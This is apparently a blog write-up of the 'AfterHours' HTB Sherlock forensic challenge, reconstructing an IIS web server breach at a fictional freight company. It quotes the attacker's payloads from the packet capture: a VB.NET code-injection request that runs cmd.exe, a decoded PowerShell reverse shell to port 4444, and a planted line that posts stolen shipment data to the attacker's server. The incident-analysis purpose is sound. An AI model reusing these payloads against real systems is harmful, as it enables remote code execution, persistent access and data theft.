---
title: "AfterHours"
description: "Rookline Freight is a regional carrier based in Gdańsk, Poland. Its partners rely on the company portal to track shipments and check dispatch updates. Late in a dispatch shift, unusual traffic on the portal caught the attention of Rookline's IT team. The team has asked you to review a network capture and a forensic collection from WEB-01. Piece together what happened during the shift. All times should be given in UTC."
publishDate: "2026-12-17"
tags: ["forensic", "easy", "network", "htb", "sherlock"]
section: "blue"
draft: False
coverImage:
  src: "/images/afterhours/logo.png"
  alt: "thumbnail"
---
I am writing this writeup during final exam season:)), so it will be updated later.<br>
We are given: `capture.pcapng` and `web01-kape.zip`

### Q1: What source IP address sent the earliest malicious requests to the portal?

Looking at `iis-w3c-window.log`, there are lots of packet requests to config files (`web.config`, `WEB~1.CON`) from `172.16.176.66`. 

```
2026-12-11 09:38:02 172.16.176.10 GET /tracking.aspx ref=RK-78481 80 - 172.16.176.30 Mozilla/5.0+(Windows+NT+10.0;+Win64;+x64)+AppleWebKit/537.36+(KHTML,+like+Gecko)+Chrome/152.0.0.0+Safari/537.36+Edg/152.0.0.0 - portal.rookline.htb 200 0 0 365 -
2026-12-11 09:39:52 172.16.176.10 GET / - 443 - 172.16.176.66 Mozilla/5.0+(X11;+Linux+x86_64;+rv:140.0)+Gecko/20100101+Firefox/140.0 - 172.16.176.10 200 0 0 1 -
2026-12-11 09:40:01 172.16.176.10 GET /tracking.aspx ref=RK-78467 80 - 172.16.176.30 Mozilla/5.0+(Windows+NT+10.0;+Win64;+x64)+AppleWebKit/537.36+(KHTML,+like+Gecko)+Chrome/152.0.0.0+Safari/537.36+Edg/152.0.0.0 - portal.rookline.htb 200 0 0 9 -
2026-12-11 09:40:04 172.16.176.10 GET /ops/ - 443 - 172.16.176.66 Mozilla/5.0+(X11;+Linux+x86_64;+rv:140.0)+Gecko/20100101+Firefox/140.0 - 172.16.176.10 401 2 5 44 -
2026-12-11 09:40:22 172.16.176.10 GET /index.html - 443 - 172.16.176.66 Mozilla/5.0+(X11;+Linux+x86_64;+rv:140.0)+Gecko/20100101+Firefox/140.0 - 172.16.176.10 200 0 0 0 -
2026-12-11 09:40:22 172.16.176.10 GET /index.html - 443 - 172.16.176.66 Mozilla/5.0+(X11;+Linux+x86_64;+rv:140.0)+Gecko/20100101+Firefox/140.0 - 172.16.176.10 200 0 0 0 -
2026-12-11 09:40:22 172.16.176.10 GET /WEB~1.CON - 443 - 172.16.176.66 Mozilla/5.0+(X11;+Linux+x86_64;+rv:140.0)+Gecko/20100101+Firefox/140.0 - 172.16.176.10 404 0 0 21 -
2026-12-11 09:40:22 172.16.176.10 GET /WEB~1.CON - 443 - 172.16.176.66 Mozilla/5.0+(X11;+Linux+x86_64;+rv:140.0)+Gecko/20100101+Firefox/140.0 - 172.16.176.10 404 0 0 2 -
2026-12-11 09:40:22 172.16.176.10 GET /WEB~2.CON - 443 - 172.16.176.66 Mozilla/5.0+(X11;+Linux+x86_64;+rv:140.0)+Gecko/20100101+Firefox/140.0 - 172.16.176.10 404 0 2 0 -
2026-12-11 09:40:22 172.16.176.10 GET /WEB~2.CON - 443 - 172.16.176.66 Mozilla/5.0+(X11;+Linux+x86_64;+rv:140.0)+Gecko/20100101+Firefox/140.0 - 172.16.176.10 404 0 2 0 -
2026-12-11 09:40:22 172.16.176.10 GET /web.config - 443 - 172.16.176.66 Mozilla/5.0+(X11;+Linux+x86_64;+rv:140.0)+Gecko/20100101+Firefox/140.0 - 172.16.176.10 404 8 0 0 -
2026-12-11 09:40:22 172.16.176.10 GET /web.config - 443 - 172.16.176.66 Mozilla/5.0+(X11;+Linux+x86_64;+rv:140.0)+Gecko/20100101+Firefox/140.0 - 172.16.176.10 404 8 0 0 -
2026-12-11 09:40:22 172.16.176.10 GET /index.html - 443 - 172.16.176.66 Mozilla/5.0+(X11;+Linux+x86_64;+rv:140.0)+Gecko/20100101+Firefox/140.0 - 172.16.176.10 200 0 0 0 bytes=9101-,256-
2026-12-11 09:40:22 172.16.176.10 GET /index.html - 443 - 172.16.176.66 Mozilla/5.0+(X11;+Linux+x86_64;+rv:140.0)+Gecko/20100101+Firefox/140.0 - 172.16.176.10 200 0 0 0 bytes=9101-,512-
2026-12-11 09:40:22 172.16.176.10 GET /index.html - 443 - 172.16.176.66 Mozilla/5.0+(X11;+Linux+x86_64;+rv:140.0)+Gecko/20100101+Firefox/140.0 - 172.16.176.10 200 0 0 1 bytes=9101-,1024-
2026-12-11 09:40:22 172.16.176.10 GET /index.html - 443 - 172.16.176.66 Mozilla/5.0+(X11;+Linux+x86_64;+rv:140.0)+Gecko/20100101+Firefox/140.0 - 172.16.176.10 200 0 0 0 bytes=9101-,2048-
2026-12-11 09:40:22 172.16.176.10 GET /index.html - 443 - 172.16.176.66 Mozilla/5.0+(X11;+Linux+x86_64;+rv:140.0)+Gecko/20100101+Firefox/140.0 - 172.16.176.10 200 0 0 0 bytes=9101-,3072-
2026-12-11 09:40:22 172.16.176.10 GET /index.html - 443 - 172.16.176.66 Mozilla/5.0+(X11;+Linux+x86_64;+rv:140.0)+Gecko/20100101+Firefox/140.0 - 172.16.176.10 200 0 0 0 bytes=9101-,4096-
2026-12-11 09:40:22 172.16.176.10 GET /index.html - 443 - 172.16.176.66 Mozilla/5.0+(X11;+Linux+x86_64;+rv:140.0)+Gecko/20100101+Firefox/140.0 - 172.16.176.10 200 0 0 0 bytes=9101-,6144-
2026-12-11 09:40:22 172.16.176.10 GET /index.html - 443 - 172.16.176.66 Mozilla/5.0+(X11;+Linux+x86_64;+rv:140.0)+Gecko/20100101+Firefox/140.0 - 172.16.176.10 200 0 0 0 bytes=9101-,8192-
2026-12-11 09:41:01 172.16.176.10 GET /health.aspx - 80 - 172.16.176.30 Mozilla/5.0+(Windows+NT+10.0;+Win64;+x64)+AppleWebKit/537.36+(KHTML,+like+Gecko)+Chrome/152.0.0.0+Safari/537.36+Edg/152.0.0.0 - portal.rookline.htb 200 0 0 91 -
...
```
After reconnaising config file, a lot of `Get /index.html` requests were sent with malformed multipart range header from `bytes=9101-,256-` to `bytes=9101-,8192-` which indicate an OOB memory read attempt.
![img](/images/afterhours/get.png)

At TCP stream 14, the `web.config` file was leaked
```xml
<body>
<div id="header"><h1>Server Error</h1></div>
<div id="content">
 <div class="content-container"><fieldset>
  <h2>404 - File or directory not found.</h2>
  <h3>The resource you are looking for might have been removed, had its name changed, or is temporarily unavailable.</h3>
 </fieldset></div>
</div>
</body>
</html>
............~.u.|..<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <appSettings>
    <add key="DispatchExportRoot" value="C:\ProgramData\Rookline\Dispatch\Exports" />
  </appSettings>
  <connectionStrings>
    <add name="Dispatch" connectionString="Data Source=.\SQLEXPRESS;Initial Catalog=RooklineDispatch;Integrated Security=True;Application Name=RooklinePortal;Connect Timeout=5;MultipleActiveResultSets=True" providerName="System.Data.SqlClient" />
  </connectionStrings>
  <system.web>
    <compilation debug="false" targetFramework="4.8" />
    <customErrors mode="On" defaultRedirect="/support.html" />
    <httpRuntime />
  </system.web>
</configuration>
..............-.|..P...7...P...7................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................................
--<q1w2e3r4t5y6u7i8o9p0zaxscdvfbgnhmjklkl>--
```
Answer: `172.16.176.66`
### Q2: Which CVE matches the behavior observed in the first set of malicious requests?
Answer: `CVE-2026-145705`
I searched for keywords relating to the `web.config` leak and an OOB CVE. Then I got `CVE-2026-145705`.
`CVE-2026-145705` <br>
References:<br> https://equixly.com/blog/2026/12/08/iis2bleed-cve-2026-145705-how-an-http-sys-crash-became-rce-on-iis/ <br>
https://iis2bleed.com/#rce

### Q3: What is the full path of the dispatch export directory listed in the exposed configuration?
Answer: `C:\ProgramData\Rookline\Dispatch\Exports`

```xml
<configuration>
  <appSettings>
    <add key="DispatchExportRoot" value="C:\ProgramData\Rookline\Dispatch\Exports" />
  </appSettings>
  <connectionStrings>
    <add name="Dispatch" connectionString="Data Source=.\SQLEXPRESS;Initial Catalog=RooklineDispatch;Integrated Security=True;Application Name=RooklinePortal;Connect Timeout=5;MultipleActiveResultSets=True" providerName="System.Data.SqlClient" />
  </connectionStrings>
  <system.web>
    <compilation debug="false" targetFramework="4.8" />
    <customErrors mode="On" defaultRedirect="/support.html" />
    <httpRuntime />
  </system.web>
</configuration>
```

### Q4: What source IP address sent the later malicious requests to the portal?
Answer: `172.16.176.207`

In `iis-w3c-window.log`, `172.16.176.207` sent a suspicious request (unreadable)

Diving deeper into the relevant tcp stream 15:
```
GET /(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8Dim%20c=HttpContext.Current%E2%80%A8Dim%20i%20As%20New%20Diagnostics.ProcessStartInfo(%E2%80%9Ccmd.exe%E2%80%9D,Chr(47)%26%E2%80%9Cc%20%E2%80%9D%26c.Request.Headers(%E2%80%9CX-C0%E2%80%9D))%E2%80%A8i.UseShellExecute=False%E2%80%A8i.RedirectStandardOutput=True%E2%80%A8i.RedirectStandardError=True'/%E2%80%A8Dim%20p=Diagnostics.Process.Start(i)%E2%80%A8Dim%20t=p.StandardError.ReadToEndAsync()%E2%80%A8Dim%20o=p.StandardOutput.ReadToEnd()%26t.Result%E2%80%A8p.WaitForExit()%E2%80%A8Dim%20b=Convert.ToBase64String(Text.Encoding.UTF8.GetBytes(o))'/%E2%80%A8c.Response.AddHeader(%E2%80%9CX-D%E2%80%9D,Math.Max(0,b.Length-40000).ToString())%E2%80%A8c.Response.AddHeader(%E2%80%9CX-X%E2%80%9D,p.ExitCode.ToString())%E2%80%A8c.Response.AddHeader(%E2%80%9CX-O%E2%80%9D,b.Substring(0,Math.Min(b.Length,40000)))%E2%80%A8c.Response.End()%E2%80%A8End%20Sub%E2%80%A8Sub%20R(__ctrl)%E2%80%A8%23Const%20P=1'/%E2%80%A8%23End%20If%E2%80%A8'k820678911'/.../.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3/default.aspx/ssssssssssssssssssssssssssssssssssssssssssssssssssssss/..?\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..?x HTTP/1.1
Accept-Encoding: identity
Host: 172.16.176.10
X-C0: echo NEMESIS_OK
Connection: close


HTTP/1.1 200 OK
Cache-Control: private
Transfer-Encoding: chunked
Server: Microsoft-IIS/10.0
X-D: 0
X-X: 0
X-O: TkVNRVNJU19PSw0K
X-AspNet-Version: 4.0.30319
X-Powered-By: ASP.NET
Date: Fri, 11 Dec 2026 09:41:09 GMT
Connection: close
```
Decoded `VB.NET`:
```vbs
#If P=0
End Sub
Shared Sub New
    Dim c = HttpContext.Current
    Dim i As New Diagnostics.ProcessStartInfo("cmd.exe", Chr(47) & "c " & c.Request.Headers("X-C0"))
    i.UseShellExecute = False
    i.RedirectStandardOutput = True
    i.RedirectStandardError = True
    Dim p = Diagnostics.Process.Start(i)
    Dim t = p.StandardError.ReadToEndAsync()
    Dim o = p.StandardOutput.ReadToEnd() & t.Result
    p.WaitForExit()
    Dim b = Convert.ToBase64String(Text.Encoding.UTF8.GetBytes(o))
    c.Response.AddHeader("X-D", Math.Max(0, b.Length - 40000).ToString())
    c.Response.AddHeader("X-X", p.ExitCode.ToString())
    c.Response.AddHeader("X-O", b.Substring(0, Math.Min(b.Length, 40000)))
    c.Response.End()
End Sub
Sub R(__ctrl)
#Const P=1
#End If
```
By smuggling `VB.NET` code via unicode characters (`%E2%80%9D` and `%E2%80%A8`) into the compilation of a WinSxS `default.aspx` file, the attacker executed `cmd.exe /c echo NEMESIS_OK` via the X-C0 header

### Q5: Which CVE was exploited in the later requests to the portal?
Answer: `CVE-2026-142748` <br>
I search for pattern `/(X(A))/`<br>
Reference: 
https://www.wiz.io/blog/cve-2026-142748-asp-net-framework-remote-code-execution-vulnerability

### Q6: Which executable opened the reverse shell connection from WEB-01?
Answer: `powershell.exe`

In tcp stream 16:
```
GET /(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8Dim%20c=HttpContext.Current%E2%80%A8Dim%20i%20As%20New%20Diagnostics.ProcessStartInfo(%E2%80%9Ccmd.exe%E2%80%9D,Chr(47)%26%E2%80%9Cc%20%E2%80%9D%26c.Request.Headers(%E2%80%9CX-C0%E2%80%9D))%E2%80%A8i.UseShellExecute=False%E2%80%A8i.RedirectStandardOutput=True%E2%80%A8i.RedirectStandardError=True'/%E2%80%A8Dim%20p=Diagnostics.Process.Start(i)%E2%80%A8Dim%20t=p.StandardError.ReadToEndAsync()%E2%80%A8Dim%20o=p.StandardOutput.ReadToEnd()%26t.Result%E2%80%A8p.WaitForExit()%E2%80%A8Dim%20b=Convert.ToBase64String(Text.Encoding.UTF8.GetBytes(o))'/%E2%80%A8c.Response.AddHeader(%E2%80%9CX-D%E2%80%9D,Math.Max(0,b.Length-40000).ToString())%E2%80%A8c.Response.AddHeader(%E2%80%9CX-X%E2%80%9D,p.ExitCode.ToString())%E2%80%A8c.Response.AddHeader(%E2%80%9CX-O%E2%80%9D,b.Substring(0,Math.Min(b.Length,40000)))%E2%80%A8c.Response.End()%E2%80%A8End%20Sub%E2%80%A8Sub%20R(__ctrl)%E2%80%A8%23Const%20P=1'/%E2%80%A8%23End%20If%E2%80%A8'k820691292'/.../.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3/default.aspx/ssssssssssssssssssssssssssssssssssssssssssssssssssssss/..?\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..\..?x HTTP/1.1
Accept-Encoding: identity
Host: 172.16.176.10
X-C0: powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AUwBvAGMAawBlAHQAcwAuAFQAYwBwAEMAbABpAGUAbgB0ACgAJwAxADcAMgAuADEANgAuADEANwA2AC4AMgAwADcAJwAsADQANAA0ADQAKQA7ACQAcwA9ACQAYwAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7ACQAYgA9AE4AZQB3AC0ATwBiAGoAZQBjAHQAIABiAHkAdABlAFsAXQAgADgAMQA5ADIAOwB3AGgAaQBsAGUAKAAoACQAbgA9ACQAcwAuAFIAZQBhAGQAKAAkAGIALAAwACwAJABiAC4ATABlAG4AZwB0AGgAKQApACAALQBnAHQAIAAwACkAewAkAGMAbQBkAD0AWwBUAGUAeAB0AC4ARQBuAGMAbwBkAGkAbgBnAF0AOgA6AFUAVABGADgALgBHAGUAdABTAHQAcgBpAG4AZwAoACQAYgAsADAALAAkAG4AKQAuAFQAcgBpAG0AKAApADsAaQBmACgAJABjAG0AZAAgAC0AZQBxACAAJwBlAHgAaQB0ACcAKQB7AGIAcgBlAGEAawB9ADsAdAByAHkAewAkAG8AdQB0AD0AKABJAG4AdgBvAGsAZQAtAEUAeABwAHIAZQBzAHMAaQBvAG4AIAAkAGMAbQBkACAAMgA+ACYAMQAgAHwAIABPAHUAdAAtAFMAdAByAGkAbgBnACkAfQBjAGEAdABjAGgAewAkAG8AdQB0AD0AKAAkAF8AIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwApAH0AOwAkAHIAPQBbAFQAZQB4AHQALgBFAG4AYwBvAGQAaQBuAGcAXQA6ADoAVQBUAEYAOAAuAEcAZQB0AEIAeQB0AGUAcwAoACQAbwB1AHQAKwAnAF8AXwBFAE4ARABfAF8AJwArACIAYABuACIAKQA7ACQAcwAuAFcAcgBpAHQAZQAoACQAcgAsADAALAAkAHIALgBMAGUAbgBnAHQAaAApAH0AOwAkAGMALgBDAGwAbwBzAGUAKAApAA==
Connection: close


HTTP/1.1 200 OK
Cache-Control: private
Transfer-Encoding: chunked
Server: Microsoft-IIS/10.0
X-D: 0
X-X: 0
X-O: IzwgQ0xJWE1MDQo8T2JqcyBWZXJzaW9uPSIxLjEuMC4xIiB4bWxucz0iaHR0cDovL3NjaGVtYXMubWljcm9zb2Z0LmNvbS9wb3dlcnNoZWxsLzIwMDQvMDQiPjxPYmogUz0icHJvZ3Jlc3MiIFJlZklkPSIwIj48VE4gUmVmSWQ9IjAiPjxUPlN5c3RlbS5NYW5hZ2VtZW50LkF1dG9tYXRpb24uUFNDdXN0b21PYmplY3Q8L1Q+PFQ+U3lzdGVtLk9iamVjdDwvVD48L1ROPjxNUz48STY0IE49IlNvdXJjZUlkIj4xPC9JNjQ+PFBSIE49IlJlY29yZCI+PEFWPlByZXBhcmluZyBtb2R1bGVzIGZvciBmaXJzdCB1c2UuPC9BVj48QUk+MDwvQUk+PE5pbCAvPjxQST4tMTwvUEk+PFBDPi0xPC9QQz48VD5Db21wbGV0ZWQ8L1Q+PFNSPi0xPC9TUj48U0Q+IDwvU0Q+PC9QUj48L01TPjwvT2JqPjxPYmogUz0icHJvZ3Jlc3MiIFJlZklkPSIxIj48VE5SZWYgUmVmSWQ9IjAiIC8+PE1TPjxJNjQgTj0iU291cmNlSWQiPjI8L0k2ND48UFIgTj0iUmVjb3JkIj48QVY+UHJlcGFyaW5nIG1vZHVsZXMgZm9yIGZpcnN0IHVzZS48L0FWPjxBST4wPC9BST48TmlsIC8+PFBJPi0xPC9QST48UEM+LTE8L1BDPjxUPkNvbXBsZXRlZDwvVD48U1I+LTE8L1NSPjxTRD4gPC9TRD48L1BSPjwvTVM+PC9PYmo+PE9iaiBTPSJwcm9ncmVzcyIgUmVmSWQ9IjIiPjxUTlJlZiBSZWZJZD0iMCIgLz48TVM+PEk2NCBOPSJTb3VyY2VJZCI+MzwvSTY0PjxQUiBOPSJSZWNvcmQiPjxBVj5QcmVwYXJpbmcgbW9kdWxlcyBmb3IgZmlyc3QgdXNlLjwvQVY+PEFJPjA8L0FJPjxOaWwgLz48UEk+LTE8L1BJPjxQQz4tMTwvUEM+PFQ+Q29tcGxldGVkPC9UPjxTUj4tMTwvU1I+PFNEPiA8L1NEPjwvUFI+PC9NUz48L09iaj48L09ianM+
X-AspNet-Version: 4.0.30319
X-Powered-By: ASP.NET
Date: Fri, 11 Dec 2026 09:46:19 GMT
Connection: close
```
Attacker execute command 
```shell
cmd.exe /c powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AUwBvAGMAawBlAHQAcwAuAFQAYwBwAEMAbABpAGUAbgB0ACgAJwAxADcAMgAuADEANgAuADEANwA2AC4AMgAwADcAJwAsADQANAA0ADQAKQA7ACQAcwA9ACQAYwAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7ACQAYgA9AE4AZQB3AC0ATwBiAGoAZQBjAHQAIABiAHkAdABlAFsAXQAgADgAMQA5ADIAOwB3AGgAaQBsAGUAKAAoACQAbgA9ACQAcwAuAFIAZQBhAGQAKAAkAGIALAAwACwAJABiAC4ATABlAG4AZwB0AGgAKQApACAALQBnAHQAIAAwACkAewAkAGMAbQBkAD0AWwBUAGUAeAB0AC4ARQBuAGMAbwBkAGkAbgBnAF0AOgA6AFUAVABGADgALgBHAGUAdABTAHQAcgBpAG4AZwAoACQAYgAsADAALAAkAG4AKQAuAFQAcgBpAG0AKAApADsAaQBmACgAJABjAG0AZAAgAC0AZQBxACAAJwBlAHgAaQB0ACcAKQB7AGIAcgBlAGEAawB9ADsAdAByAHkAewAkAG8AdQB0AD0AKABJAG4AdgBvAGsAZQAtAEUAeABwAHIAZQBzAHMAaQBvAG4AIAAkAGMAbQBkACAAMgA+ACYAMQAgAHwAIABPAHUAdAAtAFMAdAByAGkAbgBnACkAfQBjAGEAdABjAGgAewAkAG8AdQB0AD0AKAAkAF8AIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwApAH0AOwAkAHIAPQBbAFQAZQB4AHQALgBFAG4AYwBvAGQAaQBuAGcAXQA6ADoAVQBUAEYAOAAuAEcAZQB0AEIAeQB0AGUAcwAoACQAbwB1AHQAKwAnAF8AXwBFAE4ARABfAF8AJwArACIAYABuACIAKQA7ACQAcwAuAFcAcgBpAHQAZQAoACQAcgAsADAALAAkAHIALgBMAGUAbgBnAHQAaAApAH0AOwAkAGMALgBDAGwAbwBzAGUAKAApAA==
```
This PowerShell script behaves as a reverse shell connecting to `172.16.176.207:4444`.
```ps1
$c=New-Object Net.Sockets.TcpClient('172.16.176.207',4444);$s=$c.GetStream();$b=New-Object byte[] 8192;while(($n=$s.Read($b,0,$b.Length)) -gt 0){$cmd=[Text.Encoding]::UTF8.GetString($b,0,$n).Trim();if($cmd -eq 'exit'){break};try{$out=(Invoke-Expression $cmd 2>&1 | Out-String)}catch{$out=($_ | Out-String)};$r=[Text.Encoding]::UTF8.GetBytes($out+'__END__'+"`n");$s.Write($r,0,$r.Length)};$c.Close()
```

### Q7: What destination TCP port carried the reverse shell?
Answer: `4444`

### Q8: How many shipment records did the intruder's database query return?
Answer: `120`

Using filter in wireshark `ip.addr==172.16.176.207&&tcp.port ==4444` and follow tcp stream
```powershell
Get-Content C:\ProgramData\Rookline\Dispatch\Reports\manifest-health.json

{"generatedUtc":"2026-12-11T09:41:06.5958757Z","manifestSha256":"B2225DEA00BFCEF9D56A57022904CD5D9975AA0E6A3F7DD744B4C283141CA80E","shipmentRows":120}
__END__
```

### Q9: What URI path did WEB-01 send the CSV data to?
Answer: `/api/v1/dispatch`

Attacker created `C:\ProgramData\Rookline\Dispatch\Jobs\manifest-health.ps1` for data exfiltration through `http://172.16.176.207:8088/api/v1/dispatch`
```powershell
Add-Content -LiteralPath 'C:\ProgramData\Rookline\Dispatch\Jobs\manifest-health.ps1' -Value '$state=Join-Path $root "Reports\manifest-sync.state"; if((Test-Path $state) -and ((Get-Content $state -Raw).Trim() -eq $summary.manifestSha256)){ return }; try { $r=Invoke-WebRequest -UseBasicParsing -Uri "http://172.16.176.207:8088/api/v1/dispatch" -Method Post -ContentType "text/csv" -Body ([IO.File]::ReadAllBytes($manifest)); if($r.StatusCode -eq 200){ Set-Content -LiteralPath $state -Value $summary.manifestSha256 -Encoding ASCII } } catch { }'

```

### Q10: What is the full Task Scheduler path of the task that runs the modified script? Include its folder and task name.
Answer: `\Rookline\Dispatch\Manifest Health`

![img](/images/afterhours/task.png)

### Q11: Under which account does that scheduled task run?
Answer: `SYSTEM`

### Q12: What is the full path of the file the modified script uses to record a successful transfer?
Answer: `C:\ProgramData\Rookline\Dispatch\Reports\manifest-sync.state`

In `manifest-health.ps1`, the status is saved in `manifest-sync.state`.
```ps1
$state=Join-Path $root "Reports\manifest-sync.state";
```

```xml title='manifest-sync.state'
{"generatedUtc":"2026-12-11T09:51:06.3385434Z","manifestSha256":"B2225DEA00BFCEF9D56A57022904CD5D9975AA0E6A3F7DD744B4C283141CA80E","shipmentRows":120}
```